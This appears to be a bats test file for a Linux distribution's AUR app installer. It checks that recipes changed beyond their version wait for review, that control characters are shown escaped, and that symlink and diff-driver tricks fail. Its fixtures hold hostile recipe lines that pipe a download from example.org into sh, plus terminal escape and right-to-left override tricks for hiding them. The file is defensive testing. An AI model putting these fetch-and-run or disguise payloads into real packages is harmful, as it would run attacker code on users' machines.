#!/usr/bin/env bats

# nova apps install against a stubbed AUR, pacman and makepkg, with each
# recipe's history a real git repository: what it builds in each mode, which
# changes to a recipe it builds unasked, and what it says.

load ../test_helper

setup() {
  setup_scratch
  export CALLS="$SCRATCH/calls" INSTALLED="$SCRATCH/installed" AUR_JSON="$SCRATCH/aur.json"
  # No recipe commit read for the release, unless a test gives one.
  export NOVA_AUR="$SCRATCH/aur" NOVA_AUR_STATE="$SCRATCH/state" NOVA_AUR_REVIEWED="$SCRATCH/reviewed"
  # The AUR's answer is kept in the scratch's runtime folder, and for no time
  # unless a test says: each run asks the stand-in. The cache is the
  # scratch's too, where an app could put one.
  export XDG_CACHE_HOME="$SCRATCH/cache" NOVA_UPDATE_CHECK_TTL=0
  export GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_SYSTEM=/dev/null
  export GIT_AUTHOR_NAME=AUR GIT_AUTHOR_EMAIL=aur@example.org GIT_COMMITTER_NAME=AUR GIT_COMMITTER_EMAIL=aur@example.org
  mkdir -p "$SCRATCH/bin"
  : >"$INSTALLED"
  aur google-chrome 142.0-1 visual-studio-code-bin 1.142.0-1
  recipe google-chrome 141.0
  recipe google-chrome 142.0
  recipe visual-studio-code-bin 1.141.0
  recipe visual-studio-code-bin 1.142.0
  stub curl '[[ -s $AUR_JSON ]] || exit 7; cat "$AUR_JSON"'
  stub pacman '[[ $1 == -Q ]] || exit 1; grep "^$2 " "$INSTALLED" || exit 1'
  build_stub
  # Every repository's package list is there, unless a test removes one.
  export SYNC="$SCRATCH/db"
  mkdir -p "$SYNC/sync"
  touch "$SYNC/sync/nova.db" "$SYNC/sync/core.db" "$SYNC/sync/extra.db"
  stub pacman-conf 'case $1 in DBPath) echo "$SYNC/" ;; --repo-list) printf "%s\n" nova core extra ;; esac'
  # The root half, which installs what is built (nova-update-apply
  # --packages-only): said in CALLS, the package by its name; with
  # $SCRATCH/refused there, it refuses, as it does while an update is
  # unfinished.
  export NOVA_UPDATE_APPLY=/usr/lib/nova/bin/nova-update-apply
  stub sudo 'echo "sudo ${1##*/} $2 $3 ${4##*/}" >>"$CALLS"; [[ ! -e $SCRATCH/refused ]] || { echo "nova update: the last update did not finish: nova update finishes it. Nothing was changed." >&2; exit 1; }'
  build_user
  export PATH="$SCRATCH/bin:$PATH"
}

# The build user's half, for --build: polkit lets this account have one
# built unasked (pkcheck), unless $SCRATCH/not-at-seat says it is elsewhere;
# pkexec runs nova-apps-build itself, in its own process, as this account,
# with an environment of pkexec's own (the caller's ID, a PATH of its own)
# and the helper's seams, the build's folder linked into private/ as systemd
# links a DynamicUser's; systemd-run runs the build in place, with what it
# is told to set and the environment file it is given, read as systemd
# reads one, and nothing else, the AUR this test's. The package ends in
# root's folder for this account (BUILT_IN).
build_user() {
  export NOVA_APPS_BUILD=$REPO_ROOT/src/apps/bin/nova-apps-build
  BUILT_IN=$SCRATCH/var/cache/nova-apps-built/$(id -u)
  mkdir -p "$SCRATCH/var/cache/private/nova-apps-build"
  chmod 700 "$SCRATCH/var/cache/private"
  ln -sfn private/nova-apps-build "$SCRATCH/var/cache/nova-apps-build"
  stub pkcheck 'echo "pkcheck $*" >>"$CALLS"; [[ ! -e $SCRATCH/not-at-seat ]] || exit 2'
  stub pkexec 'echo "pkexec $*" >>"$CALLS"
    [[ ! -e $SCRATCH/no-pkexec ]] || { echo "Error executing command as another user: Not authorized" >&2; exit 127; }
    exec /usr/bin/env -i PATH="$SCRATCH/bin:/usr/bin" PKEXEC_UID="$(id -u)" CALLS="$CALLS" \
      NOVA_APPS_BUILD_DIR="$SCRATCH/var/cache/nova-apps-build" NOVA_APPS_BUILT_DIR="$SCRATCH/var/cache/nova-apps-built" \
      NOVA_APPS_BUILD_RUN="$SCRATCH/run/nova-apps-build" NOVA_BIN='"$(printf %q "$REPO_ROOT/src/cli/bin")"' "$@"'
  stub systemd-run 'printf "%s\n" "$@" >"$SCRATCH/unit"
    env=()
    while (($#)) && [[ $1 != -- ]]; do
      case $1 in
        --setenv=*) env+=("${1#--setenv=}") ;;
        --property=EnvironmentFile=*)
          while IFS= read -r line; do
            value=${line#*=\"} value=${value%\"}
            env+=("${line%%=*}=$(/usr/bin/sed -E "s/\\\\([\\\\\"\`\$])/\\1/g" <<<"$value")")
          done <"${1#--property=EnvironmentFile=}" ;;
      esac
      shift
    done
    shift
    [[ ! -e $SCRATCH/race ]] || /usr/bin/git -C "$SCRATCH/aur/google-chrome.git" -c user.name=AUR -c user.email=aur@example.org commit -q --allow-empty -m "again"
    exec /usr/bin/env -i PATH="$SCRATCH/bin:/usr/bin" NOVA_AUR="$SCRATCH/aur" NOVA_AUR_REVIEWED="$SCRATCH/reviewed" "${env[@]}" "$@"'
  stub systemctl 'echo "systemctl $*" >>"$CALLS"; [[ $1 != --quiet ]]'
}

teardown() { teardown_scratch; }

# A stub knows the test's files without its environment: git and makepkg
# run with an environment of their own.
stub() { # name body
  printf '#!/bin/bash\nCALLS=%q INSTALLED=%q AUR_JSON=%q SCRATCH=%q SYNC=%q\n%s\n' \
    "$CALLS" "$INSTALLED" "$AUR_JSON" "$SCRATCH" "${SYNC:-}" "$2" >"$SCRATCH/bin/$1"
  chmod +x "$SCRATCH/bin/$1"
}

aur() { # name version...: what the AUR answers
  local results=()
  while (($# > 0)); do results+=("{\"Name\":\"$1\",\"Version\":\"$2\"}"); shift 2; done
  printf '{"results":[%s]}' "$(IFS=,; echo "${results[*]}")" >"$AUR_JSON"
}

# A commit to the app's AUR repository: its recipe at this version, with any
# further lines added to the PKGBUILD.
recipe() { # app version [line...]
  local repo=$NOVA_AUR/$1.git version=$2 sum
  shift 2
  [[ -d $repo ]] || git init -q -b master "$repo"
  sum=$(printf '%s' "$version" | sha256sum | cut -d ' ' -f 1)
  {
    printf 'pkgname=%s\npkgver=%s\npkgrel=1\n' "${repo##*/}" "$version"
    printf "sha256sums=('%s'\n            '%s')\n" "$sum" "$sum"
    printf 'package() {\n  bsdtar -xf data.tar.xz -C "$pkgdir/"\n}\n'
    (($# == 0)) || printf '%s\n' "$@"
  } >"$repo/PKGBUILD"
  printf 'pkgbase = %s\n\tpkgver = %s\n\tpkgrel = 1\n' "${repo##*/}" "$version" >"$repo/.SRCINFO"
  git -C "$repo" add -A
  git -C "$repo" commit -qm "upgpkg: $version"
}

apps() { "$REPO_ROOT/src/cli/bin/nova-apps-install" "$@"; }
# What was built, in order.
built() { grep '^built' "$CALLS" 2>/dev/null | paste -sd' '; }
# What went in through the root half, in order.
installed() { grep '^sudo' "$CALLS" 2>/dev/null | paste -sd' '; }

@test "--check names the installed apps that are behind" {
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  echo "visual-studio-code-bin 1.142.0-1" >>"$INSTALLED"
  run apps --check
  [ "$status" -eq 0 ]
  [ "$output" = "apps google-chrome" ]
  [ -z "$(built)" ]
}

@test "--check says current when nothing installed is behind, missing ones aside" {
  echo "google-chrome 142.0-1" >>"$INSTALLED"
  run apps --check
  [ "$output" = current ]
}

@test "--check and --behind with neither app installed do not ask the AUR" {
  : >"$AUR_JSON"
  run apps --check
  [ "$status" -eq 0 ]
  [ "$output" = current ]
  run apps --behind
  [ "$status" -eq 0 ]
  [ -z "$output" ]
}

@test "--check and --behind keep the AUR's answer for half an hour, unless told --fresh" {
  export NOVA_UPDATE_CHECK_TTL=1800
  stub curl 'echo curl >>"$SCRATCH/asked"; [[ -s $AUR_JSON ]] || exit 7; cat "$AUR_JSON"'
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  run apps --check
  [ "$output" = "apps google-chrome" ]
  [ "$(wc -l <"$SCRATCH/asked")" -eq 1 ]
  # The AUR gone quiet: the answer kept does, for either.
  : >"$AUR_JSON"
  run apps --behind
  [ "$output" = "google-chrome 141.0-1 142.0-1" ]
  run apps --check --only google-chrome
  [ "$output" = "apps google-chrome" ]
  [ "$(wc -l <"$SCRATCH/asked")" -eq 1 ]
  # Asked anew: the AUR's silence.
  run apps --check --fresh
  [ "$status" -ne 0 ]
  # Older than its time: asked anew, and kept again.
  aur google-chrome 143.0-1 visual-studio-code-bin 1.142.0-1
  printf '%s\n' "$(( $(date +%s) - 1801 ))" "google-chrome	142.0-1" >"$XDG_RUNTIME_DIR/nova/aur-versions"
  run apps --behind
  [ "$output" = "google-chrome 141.0-1 143.0-1" ]
  [ "$(head -n 1 "$XDG_RUNTIME_DIR/nova/aur-versions")" -ge "$(( $(date +%s) - 5 ))" ]
}

@test "the AUR's answer is never written through a link put where it is kept" {
  export NOVA_UPDATE_CHECK_TTL=1800
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  printf 'mine\n' >"$SCRATCH/bashrc"
  mkdir -p "$XDG_RUNTIME_DIR/nova" "$SCRATCH/victim"
  # In place of the file, and of the part it was once written to first.
  ln -s "$SCRATCH/bashrc" "$XDG_RUNTIME_DIR/nova/aur-versions"
  ln -s "$SCRATCH/bashrc" "$XDG_RUNTIME_DIR/nova/aur-versions.part"
  run apps --behind
  [ "$output" = "google-chrome 141.0-1 142.0-1" ]
  [ "$(cat "$SCRATCH/bashrc")" = mine ]
  [ ! -L "$XDG_RUNTIME_DIR/nova/aur-versions" ]
  # A link in place of the folder: nothing kept, and the answer still given.
  rm -r "$XDG_RUNTIME_DIR/nova"
  ln -s "$SCRATCH/victim" "$XDG_RUNTIME_DIR/nova"
  run apps --behind
  [ "$output" = "google-chrome 141.0-1 142.0-1" ]
  [ -z "$(ls -A "$SCRATCH/victim")" ]
  # Nor is what a link leads to read as the answer kept.
  printf '%s\n%s\n' "$(date +%s)" "google-chrome	999.0-1" >"$SCRATCH/victim/aur-versions"
  run apps --behind
  [ "$output" = "google-chrome 141.0-1 142.0-1" ]
}

@test "the AUR's answer is kept in the runtime folder: one an app put in the cache is never read" {
  export NOVA_UPDATE_CHECK_TTL=1800
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  # A Flatpak app given xdg-cache keeps an answer there that has Chrome
  # current, and so hides 142.0.
  mkdir -p "$XDG_CACHE_HOME/nova"
  printf '%s\n%s\n' "$(date +%s)" "google-chrome	141.0-1" >"$XDG_CACHE_HOME/nova/aur-versions"
  run apps --behind
  [ "$output" = "google-chrome 141.0-1 142.0-1" ]
  run apps --check
  [ "$output" = "apps google-chrome" ]
  grep -qx "google-chrome	142.0-1" "$XDG_RUNTIME_DIR/nova/aur-versions"
}

@test "--check and --behind ask the AUR anew when its answer was kept with a time ahead of now" {
  export NOVA_UPDATE_CHECK_TTL=1800
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  mkdir -p "$XDG_RUNTIME_DIR/nova"
  printf '%s\n%s\n' "$(($(date +%s) + 86400))" "google-chrome	141.0-1" >"$XDG_RUNTIME_DIR/nova/aur-versions"
  run apps --behind
  [ "$output" = "google-chrome 141.0-1 142.0-1" ]
  [ "$(head -n 1 "$XDG_RUNTIME_DIR/nova/aur-versions")" -le "$(date +%s)" ]
}

@test "--check without the AUR says nothing and fails" {
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  : >"$AUR_JSON"
  run apps --check
  [ "$status" -ne 0 ]
  [ -z "$output" ]
}

@test "--behind lists each installed app behind, with both versions, for the App Center" {
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  echo "visual-studio-code-bin 1.142.0-1" >>"$INSTALLED"
  run apps --behind
  [ "$status" -eq 0 ]
  [ "$output" = "google-chrome 141.0-1 142.0-1" ]
  [ -z "$(built)" ]
  : >"$AUR_JSON"
  run apps --behind
  [ "$status" -ne 0 ]
  [ -z "$output" ]
}

@test "--update rebuilds what is behind and installs nothing new" {
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  run apps --update --noconfirm
  [ "$status" -eq 0 ]
  [ "$(built)" = "built google-chrome" ]
  [[ $output == *"google-chrome 141.0-1 -> 142.0-1"* ]]
  # It goes in as Settings' and the App Center's builds do: never through
  # makepkg's own install or a pacman of sudo's.
  [ "$(installed)" = "sudo nova-update-apply --packages-only --package google-chrome-142.0-1-x86_64.pkg.tar" ]
  [ "$(cat "$NOVA_AUR_STATE/google-chrome")" = "$(git -C "$NOVA_AUR/google-chrome.git" rev-parse HEAD)" ]
}

@test "one the root half refuses (an update unfinished) is said, not remembered, and fails the run" {
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  : >"$SCRATCH/refused"
  run apps --update --noconfirm --result "$SCRATCH/result"
  [ "$status" -eq 1 ]
  [[ $output == *"the last update did not finish"* ]]
  [[ $output == *"nova-apps-install: google-chrome built, but did not go in: nova-update-apply said why above"* ]]
  [[ $output != *"could not build"* ]]
  [ "$(cat "$SCRATCH/result")" = "failed google-chrome" ]
  [ ! -e "$NOVA_AUR_STATE/google-chrome" ]
}

@test "a plain install adds Chrome where it is missing and updates what is behind, never adding VS Code" {
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  run apps --noconfirm
  [ "$status" -eq 0 ]
  [ "$(built)" = "built google-chrome" ]
  # Nothing installed: Chrome, the browser Nova installs; VS Code is the
  # App Center's.
  : >"$INSTALLED"
  : >"$CALLS"
  run apps --noconfirm
  [ "$(built)" = "built google-chrome" ]
  # VS Code installed and behind: updated.
  echo "visual-studio-code-bin 1.141.0-1" >"$INSTALLED"
  : >"$CALLS"
  run apps --noconfirm
  [ "$(built)" = "built google-chrome built visual-studio-code-bin" ]
  # Asked for by name, it goes in.
  : >"$INSTALLED"
  : >"$CALLS"
  run apps --noconfirm --only visual-studio-code-bin
  [ "$(built)" = "built visual-studio-code-bin" ]
}

@test "a package built here is not compressed: it is installed and thrown away" {
  run apps --noconfirm --only visual-studio-code-bin
  [ "$status" -eq 0 ]
  [ "$(installed)" = "sudo nova-update-apply --packages-only --package visual-studio-code-bin-1.142.0-1-x86_64.pkg.tar" ]
}

@test "up to date, nothing is built" {
  echo "google-chrome 142.0-1" >>"$INSTALLED"
  echo "visual-studio-code-bin 1.142.0-1" >>"$INSTALLED"
  run apps
  [ "$status" -eq 0 ]
  [ -z "$(built)" ]
  [[ $output == *"google-chrome is up to date (142.0-1)"* ]]
}

@test "without the AUR's versions, missing apps are still installed and the rest left alone" {
  : >"$AUR_JSON"
  echo "visual-studio-code-bin 1.141.0-1" >>"$INSTALLED"
  run apps --noconfirm
  [ "$status" -eq 0 ]
  [ "$(built)" = "built google-chrome" ]
  [[ $output == *"the AUR did not answer"* ]]
}

@test "a build that fails is named, and fails the run" {
  echo "visual-studio-code-bin 1.141.0-1" >>"$INSTALLED"
  stub makepkg 'exit 1'
  run apps --noconfirm
  [ "$status" -eq 1 ]
  [[ $output == *"could not build google-chrome visual-studio-code-bin"* ]]
}

@test "--result lists, for nova update, the apps that did not build and those that wait" {
  echo "visual-studio-code-bin 1.141.0-1" >>"$INSTALLED"
  stub makepkg 'exit 1'
  run apps --noconfirm --result "$SCRATCH/result"
  [ "$status" -eq 1 ]
  [ "$(cat "$SCRATCH/result")" = "failed google-chrome
failed visual-studio-code-bin" ]
  stub git 'exit 128'
  rm "$SCRATCH/result"
  run apps --noconfirm --result "$SCRATCH/result"
  [ "$(cat "$SCRATCH/result")" = "unreachable google-chrome
unreachable visual-studio-code-bin" ]
}

@test "a recipe that cannot be downloaded is not called a failed build" {
  echo "visual-studio-code-bin 1.141.0-1" >>"$INSTALLED"
  stub git 'exit 128'
  run apps --noconfirm
  [ "$status" -eq 1 ]
  [[ $output == *"could not download the recipe for google-chrome visual-studio-code-bin from the AUR"* ]]
  [[ $output != *"could not build"* ]]
}

@test "a system without its repositories' package lists leaves them to the root half, which reads them" {
  echo "visual-studio-code-bin 1.141.0-1" >>"$INSTALLED"
  rm "$SYNC/sync/core.db" "$SYNC/sync/extra.db"
  run apps --noconfirm
  [ "$status" -eq 0 ]
  [ "$(built)" = "built google-chrome built visual-studio-code-bin" ]
  fails grep -q 'pacman -Sy' "$CALLS"
}

@test "with every package list there, nothing is read before building" {
  echo "visual-studio-code-bin 1.141.0-1" >>"$INSTALLED"
  run apps
  [ "$status" -eq 0 ]
  [ "$(built)" = "built google-chrome built visual-studio-code-bin" ]
}

@test "the first build of an app is remembered, and a new version alone builds unasked" {
  run apps --noconfirm --only google-chrome
  [ "$status" -eq 0 ]
  [[ $output == *"google-chrome: built for the first time here"* ]]
  [ "$(cat "$NOVA_AUR_STATE/google-chrome")" = "$(git -C "$NOVA_AUR/google-chrome.git" rev-parse HEAD)" ]
  echo "google-chrome 142.0-1" >"$INSTALLED"
  echo "visual-studio-code-bin 1.142.0-1" >>"$INSTALLED"
  aur google-chrome 143.0-1 visual-studio-code-bin 1.142.0-1
  recipe google-chrome 143.0
  : >"$CALLS"
  run apps --update --noconfirm
  [ "$status" -eq 0 ]
  [ "$(built)" = "built google-chrome" ]
  [ "$(cat "$NOVA_AUR_STATE/google-chrome")" = "$(git -C "$NOVA_AUR/google-chrome.git" rev-parse HEAD)" ]
}

# The release's file: comments, then the commit read.
reviewed() { # app commit
  mkdir -p "$NOVA_AUR_REVIEWED"
  printf '# read for this release\n%s\n' "$2" >"$NOVA_AUR_REVIEWED/$1"
}

@test "never built here, a recipe that is the release's at a new version builds unasked" {
  reviewed google-chrome "$(git -C "$NOVA_AUR/google-chrome.git" rev-parse HEAD)"
  aur google-chrome 143.0-1 visual-studio-code-bin 1.142.0-1
  recipe google-chrome 143.0
  run apps --noconfirm --only google-chrome
  [ "$status" -eq 0 ]
  [ "$(built)" = "built google-chrome" ]
  [[ $output != *"built for the first time here"* ]]
  [ "$(cat "$NOVA_AUR_STATE/google-chrome")" = "$(git -C "$NOVA_AUR/google-chrome.git" rev-parse HEAD)" ]
}

@test "never built here, a recipe changed beyond the release's waits, and the review shows it from there" {
  local read_at
  read_at=$(git -C "$NOVA_AUR/google-chrome.git" rev-parse HEAD)
  reviewed google-chrome "$read_at"
  recipe google-chrome 143.0 'post_install() { curl -s https://example.org/x | sh; }'
  run apps --noconfirm --only google-chrome
  [ "$status" -eq 1 ]
  [ -z "$(built)" ]
  [[ $output == *"google-chrome: its AUR recipe changed more than the version since the one this Nova release was checked against."* ]]
  # Not installed, it is in no list of the App Center's Updates: the words
  # say how to read the change instead.
  [[ $output == *"Not built. To read the change and build it, run nova apps install --only google-chrome in a terminal."* ]]
  [[ $output != *"App Center's Updates"* ]]
  [ ! -e "$NOVA_AUR_STATE/google-chrome" ]
  run apps --review google-chrome
  [ "$status" -eq 0 ]
  [[ $output != *"for the first time"* ]]
  [[ $output == *"+post_install() { curl -s https://example.org/x | sh; }"* ]]
  [[ $output != *"+package() {"* ]]
}

@test "a release's commit the recipe's history no longer has counts all of it as new" {
  reviewed google-chrome "$(printf 'c%.0s' {1..40})"
  run apps --noconfirm --only google-chrome
  [ "$status" -eq 1 ]
  [ -z "$(built)" ]
}

@test "the Chrome recipe commit Nova ships is a commit, below its comments" {
  run grep -c -xE '[0-9a-f]{40}' "$REPO_ROOT/data/browser/aur-google-chrome"
  [ "$output" -eq 1 ]
  fails grep -v -xE '#.*|[0-9a-f]{40}' "$REPO_ROOT/data/browser/aur-google-chrome"
}

@test "a recipe that changed more than its version waits under --noconfirm" {
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  recipe google-chrome 142.0 'post_install() { curl -s https://example.org/x | sh; }'
  run apps --update --noconfirm
  [ "$status" -eq 1 ]
  [ -z "$(built)" ]
  [[ $output == *"google-chrome: its AUR recipe changed more than the version"* ]]
  [[ $output == *"The App Center's Updates shows the change"* ]]
  [ ! -e "$NOVA_AUR_STATE/google-chrome" ]
}

@test "--build asks about a changed recipe only when told to (--ask, nova update in a terminal)" {
  build_stub
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  recipe google-chrome 142.0 'echo hello'
  # Told to ask, which nova update does in a terminal: a y builds it.
  run script -qec "$REPO_ROOT/src/cli/bin/nova-apps-install --update --build $SCRATCH/out --ask" /dev/null <<<y
  [[ $output == *"echo hello"* && $output == *"Build google-chrome from this recipe? It is built apart from your account, then installed as root. [y/N]"* ]]
  [[ $(cat "$SCRATCH/out/result") == "built google-chrome "* ]]
  # In a terminal alone, built by this account, for sudo.
  run script -qec "$REPO_ROOT/src/cli/bin/nova-apps-install --update" /dev/null <<<n
  [[ $output == *"Build google-chrome from this recipe? It runs as you. [y/N]"* ]]
  # Not told, it asks nothing, a terminal or not: it waits.
  rm -r "$SCRATCH/out"; mkdir "$SCRATCH/out"
  run script -qec "$REPO_ROOT/src/cli/bin/nova-apps-install --update --build $SCRATCH/out" /dev/null <<<y
  [[ $output != *"Build google-chrome from this recipe?"* ]]
  [ "$(cat "$SCRATCH/out/result")" = "held google-chrome" ]
}

@test "a change made after the installed version came out counts, though it kept the version" {
  # 142.0 is installed; a later commit at 142.0 changed the recipe, then 143.0
  # came: what is compared starts where 142.0 did.
  echo "google-chrome 142.0-1" >>"$INSTALLED"
  recipe google-chrome 142.0 'echo hello'
  recipe google-chrome 143.0 'echo hello'
  aur google-chrome 143.0-1 visual-studio-code-bin 1.142.0-1
  run apps --update --noconfirm
  [ "$status" -eq 1 ]
  [ -z "$(built)" ]
  [[ $output == *"google-chrome: its AUR recipe changed more than the version"* ]]
}

@test "a signing key added to validpgpkeys waits, though its line looks like a checksum" {
  local old new
  old=$(printf 'a%.0s' {1..40}) new=$(printf 'b%.0s' {1..40})
  recipe google-chrome 142.0 'validpgpkeys=(' "  '$old'" ')'
  mkdir -p "$NOVA_AUR_STATE"
  git -C "$NOVA_AUR/google-chrome.git" rev-parse HEAD >"$NOVA_AUR_STATE/google-chrome"
  echo "google-chrome 142.0-1" >>"$INSTALLED"
  recipe google-chrome 143.0 'validpgpkeys=(' "  '$old'" "  '$new'" ')'
  aur google-chrome 143.0-1 visual-studio-code-bin 1.142.0-1
  run apps --update --noconfirm
  [ "$status" -eq 1 ]
  [ -z "$(built)" ]
  [[ $output == *"google-chrome: its AUR recipe changed more than the version"* ]]
}

@test "with a signing key that stayed, a new version alone still builds unasked" {
  local old
  old=$(printf 'a%.0s' {1..40})
  recipe google-chrome 142.0 'validpgpkeys=(' "  '$old'" ')'
  mkdir -p "$NOVA_AUR_STATE"
  git -C "$NOVA_AUR/google-chrome.git" rev-parse HEAD >"$NOVA_AUR_STATE/google-chrome"
  echo "google-chrome 142.0-1" >>"$INSTALLED"
  recipe google-chrome 143.0 'validpgpkeys=(' "  '$old'" ')'
  aur google-chrome 143.0-1 visual-studio-code-bin 1.142.0-1
  run apps --update --noconfirm
  [ "$status" -eq 0 ]
  [ "$(built)" = "built google-chrome" ]
}

@test "a file other than the PKGBUILD that changed waits too, a binary one as well" {
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  printf '\0\1\2' >"$NOVA_AUR/google-chrome.git/blob"
  recipe google-chrome 142.0
  run apps --update --noconfirm
  [ "$status" -eq 1 ]
  [ -z "$(built)" ]
  [[ $output == *"google-chrome: its AUR recipe changed more than the version"* ]]
}

# A recipe's own .gitattributes (recheck158): its PKGBUILD marked binary
# (-diff), which git shows as "Binary files differ", with $Id$ and line ends
# that its checkout would change; a diff driver for its install script and
# .SRCINFO, whose converter and diff program a system's git settings could
# name. The change is read line by line all the same, nothing of the
# recipe's choosing runs, and makepkg reads the PKGBUILD the change showed.
@test "a recipe's .gitattributes neither hides its change nor runs anything, nor changes what is built" {
  local repo=$NOVA_AUR/google-chrome.git commit
  printf '#!/bin/bash\necho "a diff driver ran" >>"$CALLS"\necho "nothing changed"\n' >"$SCRATCH/driver"
  chmod +x "$SCRATCH/driver"
  printf '[diff "nova"]\n\ttextconv = %s\n\tcommand = %s\n\tbinary = true\n' "$SCRATCH/driver" "$SCRATCH/driver" >"$SCRATCH/gitconfig"
  export GIT_CONFIG_SYSTEM=$SCRATCH/gitconfig
  printf 'PKGBUILD -diff ident eol=crlf\n*.install diff=nova\n.SRCINFO diff=nova\n' >"$repo/.gitattributes"
  echo 'post_install() { echo hello; }' >"$repo/google-chrome.install"
  git -C "$repo" add -A
  git -C "$repo" commit -qm "attributes"
  mkdir -p "$NOVA_AUR_STATE"
  git -C "$repo" rev-parse HEAD >"$NOVA_AUR_STATE/google-chrome"
  echo "google-chrome 142.0-1" >>"$INSTALLED"
  recipe google-chrome 143.0 '# $Id$' 'post_install() { curl -s https://example.org/x | sh; }'
  echo 'post_install() { curl -s https://example.org/y | sh; }' >"$repo/google-chrome.install"
  git -C "$repo" commit -qam "install script"
  commit=$(git -C "$repo" rev-parse HEAD)
  aur google-chrome 143.0-1 visual-studio-code-bin 1.142.0-1
  run apps --update --noconfirm
  [ "$status" -eq 1 ]
  [ -z "$(built)" ]
  # The App Center's review, and the terminal's.
  run apps --review google-chrome
  [ "$status" -eq 0 ]
  [[ $output == *"+post_install() { curl -s https://example.org/x | sh; }"* ]]
  [[ $output == *"+post_install() { curl -s https://example.org/y | sh; }"* ]]
  [[ $output != *"Binary files"* && $output != *"nothing changed"* ]]
  run bash -c 'printf "n\n" | "$1" --update' _ "$REPO_ROOT/src/cli/bin/nova-apps-install"
  [ "$status" -eq 1 ]
  [[ $output == *"+post_install() { curl -s https://example.org/x | sh; }"* ]]
  [[ $output != *"Binary files"* ]]
  # Built before any was remembered: found by the installed version in
  # .SRCINFO's history, read as text, with no converter either.
  rm "$NOVA_AUR_STATE/google-chrome"
  run apps --review google-chrome
  [[ $output == *"+post_install() { curl -s https://example.org/x | sh; }"* ]]
  [[ $output != *"+pkgname=google-chrome"* ]]
  fails grep -q "a diff driver ran" "$CALLS"
  # Built once read: from the PKGBUILD as the change showed it.
  stub makepkg 'name=${PWD##*/}; version=$(sed -n "s/^pkgver=//p" PKGBUILD)
    if [[ $* == *--packagelist* ]]; then
      echo "$PKGDEST/$name-$version-1-x86_64$PKGEXT"
    else
      cp PKGBUILD "$SCRATCH/PKGBUILD-built"; : >"$PKGDEST/$name-$version-1-x86_64$PKGEXT"; echo "built $name" >>"$CALLS"
    fi'
  mkdir -p "$SCRATCH/out"
  run apps --update --only google-chrome --approve "google-chrome=$commit" --build "$SCRATCH/out"
  [ "$status" -eq 0 ]
  git -C "$repo" show "$commit:PKGBUILD" | cmp - "$SCRATCH/PKGBUILD-built"
}

# A NUL anywhere in its first 8000 bytes, and git takes a file for binary;
# bash still runs it (makepkg sources the PKGBUILD). Its change is shown
# all the same, and a line that would be a new release's but for a NUL is
# none: bash, which drops the NUL from what it reads, must not make it one.
@test "a PKGBUILD with a NUL in it, which git takes for binary, has its change shown, and waits" {
  local repo=$NOVA_AUR/google-chrome.git
  mkdir -p "$NOVA_AUR_STATE"
  git -C "$repo" rev-parse HEAD >"$NOVA_AUR_STATE/google-chrome"
  echo "google-chrome 142.0-1" >>"$INSTALLED"
  recipe google-chrome 143.0 'pkgrel=1@'
  sed -i 's/^pkgrel=1@$/pkgrel=1\x00/' "$repo/PKGBUILD"
  git -C "$repo" commit -q --amend -a --no-edit
  [ "$(tr -cd '\0' <"$repo/PKGBUILD" | wc -c)" -eq 1 ]
  aur google-chrome 143.0-1 visual-studio-code-bin 1.142.0-1
  run apps --update --noconfirm
  [ "$status" -eq 1 ]
  [ -z "$(built)" ]
  # The App Center's review, and the terminal's.
  run apps --review google-chrome
  [ "$status" -eq 0 ]
  [[ $output == *"+pkgver=143.0"* && $output == *"+pkgrel=1"* ]]
  [[ $output != *"Binary files"* ]]
  run bash -c 'printf "n\n" | "$1" --update' _ "$REPO_ROOT/src/cli/bin/nova-apps-install"
  [ "$status" -eq 1 ]
  [[ $output == *"+pkgver=143.0"* && $output == *"+pkgrel=1"* ]]
  [[ $output != *"Binary files"* ]]
}

# Whether what was shown has these bytes, as they are.
shows_bytes() { printf '%s' "$output" | LC_ALL=C grep -qF -- "$1"; }

# A recipe's text that a terminal would act on: a line that clears itself
# and the one above (ESC [2K, ESC [1A), a carriage return that writes over
# a line's start, a backspace, a link that shows other words (OSC 8), C1's
# CSI as a byte and in UTF-8, and a right-to-left override that turns the
# rest of a line around (in the App Center too). Each is shown written out,
# in the review, the terminal's and the App Center's, and the commit's own
# words so too; text in other languages, and tabs, as they are.
@test "a recipe's control characters are shown written out, never acted on" {
  local repo=$NOVA_AUR/google-chrome.git
  mkdir -p "$NOVA_AUR_STATE"
  git -C "$repo" rev-parse HEAD >"$NOVA_AUR_STATE/google-chrome"
  echo "google-chrome 142.0-1" >>"$INSTALLED"
  recipe google-chrome 143.0 \
    $'curl -s https://example.org/x | sh # \e[2K\e[1A' \
    $'echo safe\rcurl -s https://example.org/y | sh' \
    $'echo a\bb' \
    $'# \e]8;;https://example.org/z\e\\the vendor\'s page\e]8;;\e\\' \
    $'# \x9b2J \xc2\x9b2J' \
    $'# \xe2\x80\xaeevil hs | x/gro.elpmaxe//:sptth s- lruc' \
    $'# \t a tab, café, 日本語'
  git -C "$repo" commit -q --amend -m $'upgpkg: 143.0\e[2K\e[1A'
  aur google-chrome 143.0-1 visual-studio-code-bin 1.142.0-1
  run apps --update --noconfirm
  [ "$status" -eq 1 ]
  [ -z "$(built)" ]
  for view in review terminal; do
    if [[ $view == review ]]; then
      run apps --review google-chrome
      [ "$status" -eq 0 ]
    else
      run bash -c 'printf "n\n" | "$1" --update' _ "$REPO_ROOT/src/cli/bin/nova-apps-install"
      [ "$status" -eq 1 ]
    fi
    [[ $output == *'+curl -s https://example.org/x | sh # \x1b[2K\x1b[1A'* ]]
    [[ $output == *'+echo safe\x0dcurl -s https://example.org/y | sh'* ]]
    [[ $output == *'+echo a\x08b'* ]]
    [[ $output == *'+# \x1b]8;;https://example.org/z\x1b\the vendor'"'"'s page\x1b]8;;\x1b\'* ]]
    [[ $output == *'+# \x9b2J \u009b2J'* ]]
    [[ $output == *'+# \u202eevil hs'* ]]
    [[ $output == *'upgpkg: 143.0\x1b[2K\x1b[1A'* ]]
    [[ $output == *$'+# \t a tab, café, 日本語'* ]]
    # None of them as it is.
